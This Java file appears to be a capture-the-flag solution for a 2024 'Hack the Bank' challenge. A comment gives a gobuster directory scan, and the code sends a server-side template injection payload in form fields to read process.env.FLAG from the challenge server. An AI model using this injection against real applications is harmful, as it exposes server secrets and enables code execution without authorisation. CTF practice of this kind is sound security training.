package org.konstantinafonin.hackthebank.year2024;

import org.konstantinafonin.hackthebank.year2024.common.HttpCalls;

import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.Map;

public class Door4 {

    // cd /Users/konstantinafonin/__/PROJECTS/GITHUB/adventofcode/src/main/resources/hackthebank/year2024/door4
    // gobuster dir -u http://santawishlist.norwayeast.azurecontainer.io:3000 -w common.txt

    public static void main(String[] args) throws Exception {

        String injection = """
                %><%
                result = process.env.FLAG;
                %><%=result%>
                """;

        String baseUrl = "http://santawishlist.norwayeast.azurecontainer.io:3000/";

        String result = HttpCalls.callEndpoint(baseUrl + "submit", "POST",
                Map.of(
                        "name", injection,
                        "item", "%><%=7*7%>"
                ));

        System.out.println(result);

        result = HttpCalls.callEndpoint(baseUrl + "wishlist", "GET",
                Map.of("name", injection)
        );

        System.out.println(result);

    }

}
